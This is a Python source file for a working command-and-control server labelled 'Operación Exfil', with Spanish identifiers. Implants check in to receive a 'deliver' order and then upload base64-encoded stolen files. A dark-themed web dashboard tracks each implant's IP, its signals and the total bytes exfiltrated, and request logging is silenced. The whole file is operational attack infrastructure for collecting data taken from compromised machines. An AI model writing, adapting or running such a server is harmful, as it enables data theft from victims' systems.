#!/usr/bin/env python3
"""servidor.py — CENTRO DE CONTROL de Operación Exfil

Recibe señales de los implantes y guarda lo que entregan.
Rutas:
  POST /ping     {"nombre": "..."}                    → {"orden": "entregar" | "nada"}
  POST /entrega  {"nombre", "archivo", "contenido"}   → {"recibido": true}  (contenido = base64)
  GET  /         → centro de control web (se refresca solo)
"""
import base64
import json
import os
import time
from http.server import BaseHTTPRequestHandler, HTTPServer

PUERTO = int(os.environ.get("PORT", "9000"))
ARRANQUE = time.strftime("%H:%M:%S")

implantes = {}   # nombre -> {"ip", "visto", "seniales", "entrego"}
entregas = []    # {"quien", "archivo", "peso", "cuando", "muestra"}


def reloj():
    return time.strftime("%H:%M:%S")


def pagina():
    total_peso = sum(e["peso"] for e in entregas)

    filas = "".join(
        "<tr>"
        f"<td class='{ 'hecho' if v['entrego'] else 'pend' }'>◉</td>"
        f"<td>{k}</td>"
        f"<td class='apagado'>{v['ip']}</td>"
        f"<td class='apagado'>{v['visto']}</td>"
        f"<td class='apagado'>{v['seniales']}</td>"
        f"<td class='{ 'hecho' if v['entrego'] else 'pend' }'>{'ENTREGADO' if v['entrego'] else 'en espera'}</td>"
        "</tr>"
        for k, v in implantes.items()
    ) or "<tr><td colspan='6' class='apagado'>— sin señales todavía —</td></tr>"

    paquetes = "".join(
        f"<div class='paquete'><div class='cabecera'>"
        f"<span class='alerta'>▼ {e['archivo']}</span>"
        f"<span class='apagado'>{e['quien']} · {e['cuando']} · {e['peso']} bytes</span>"
        f"</div><pre>{e['muestra']}</pre></div>"
        for e in reversed(entregas[-6:])
    ) or "<div class='paquete apagado'>bandeja vacía… por ahora</div>"

    return f"""<!doctype html><html lang="es"><head><meta charset="utf-8">
<meta http-equiv="refresh" content="3"><title>CENTRO DE CONTROL</title>
<style>
  body{{background:#070b07;color:#d7f5df;font:13px/1.55 Consolas,monospace;margin:0;padding:20px 28px}}
  .barra{{display:flex;justify-content:space-between;border-bottom:1px solid #1d3320;padding-bottom:10px;margin-bottom:16px}}
  .barra h1{{font-size:16px;letter-spacing:3px;color:#7dff9e;margin:0}}
  .vivo{{color:#ffd166;font-size:11px;letter-spacing:2px;animation:p 1.1s infinite}}
  @keyframes p{{50%{{opacity:.2}}}}
  .cifras{{display:flex;gap:12px;margin-bottom:18px}}
  .cifra{{flex:1;background:#0c130c;border:1px solid #1d3320;border-radius:4px;padding:10px 14px}}
  .cifra b{{display:block;font-size:24px;color:#7dff9e}}
  .cifra span{{font-size:10px;letter-spacing:2px;color:#4e6b52}}
  .cols{{display:grid;grid-template-columns:1.15fr 1fr;gap:18px}}
  h2{{font-size:11px;letter-spacing:2px;color:#4e6b52;margin:0 0 8px}}
  table{{width:100%;border-collapse:collapse;background:#0c130c;border:1px solid #1d3320}}
  th{{text-align:left;font-size:10px;letter-spacing:1px;color:#4e6b52;padding:8px 10px;border-bottom:1px solid #1d3320}}
  td{{padding:6px 10px;border-bottom:1px solid #11200f}}
  .hecho{{color:#7dff9e}} .pend{{color:#ffd166}} .apagado{{color:#4e6b52}} .alerta{{color:#ff5c7a}}
  .paquete{{background:#0c130c;border:1px solid #1d3320;border-radius:4px;padding:10px 12px;margin-bottom:10px}}
  .cabecera{{display:flex;justify-content:space-between;margin-bottom:6px}}
  pre{{color:#7dff9e;font-size:11px;white-space:pre-wrap;margin:0}}
</style></head><body>
<div class="barra"><h1>▚ CENTRO DE CONTROL — OPERACIÓN EXFIL</h1>
<span class="vivo">EN LÍNEA · desde {ARRANQUE} · ahora {reloj()}</span></div>
<div class="cifras">
  <div class="cifra"><b>{len(implantes)}</b><span>IMPLANTES</span></div>
  <div class="cifra"><b>{len(entregas)}</b><span>PAQUETES</span></div>
  <div class="cifra"><b>{total_peso}</b><span>BYTES FUERA</span></div>
</div>
<div class="cols">
  <div><h2>// IMPLANTES ACTIVOS</h2>
    <table><tr><th></th><th>NOMBRE</th><th>IP</th><th>ÚLTIMA SEÑAL</th><th>N°</th><th>PAQUETE</th></tr>
    {filas}</table></div>
  <div><h2>// PAQUETES RECIBIDOS</h2>{paquetes}</div>
</div></body></html>"""


class Control(BaseHTTPRequestHandler):
    def cuerpo_json(self):
        largo = int(self.headers.get("Content-Length", 0))
        return json.loads(self.rfile.read(largo) or b"{}")

    def contestar(self, datos, codigo=200, tipo="application/json"):
        salida = datos if isinstance(datos, bytes) else json.dumps(datos).encode()
        self.send_response(codigo)
        self.send_header("Content-Type", tipo)
        self.end_headers()
        self.wfile.write(salida)

    def do_GET(self):
        self.contestar(pagina().encode(), tipo="text/html; charset=utf-8")

    def do_POST(self):
        datos = self.cuerpo_json()
        if self.path == "/ping":
            nombre = datos.get("nombre", "anon")
            ficha = implantes.setdefault(nombre, {"ip": self.client_address[0],
                                                  "visto": reloj(), "seniales": 0,
                                                  "entrego": False})
            ficha["visto"] = reloj()
            ficha["seniales"] += 1
            ficha["ip"] = self.client_address[0]
            self.contestar({"orden": "nada" if ficha["entrego"] else "entregar"})
        elif self.path == "/entrega":
            crudo = base64.b64decode(datos.get("contenido", ""))
            nombre = datos.get("nombre", "anon")
            entregas.append({"quien": nombre, "archivo": datos.get("archivo", "?"),
                             "peso": len(crudo), "cuando": reloj(),
                             "muestra": crudo[:280].decode(errors="replace")})
            if nombre in implantes:
                implantes[nombre]["entrego"] = True
            print(f"  [+] paquete de {nombre}: {datos.get('archivo')} ({len(crudo)} B)")
            self.contestar({"recibido": True})
        else:
            self.contestar({"error": "ruta desconocida"}, 404)

    def log_message(self, *a):
        pass  # silencio de radio


if __name__ == "__main__":
    print(f"[*] CENTRO DE CONTROL en :{PUERTO} — http://localhost:{PUERTO}")
    HTTPServer(("0.0.0.0", PUERTO), Control).serve_forever()
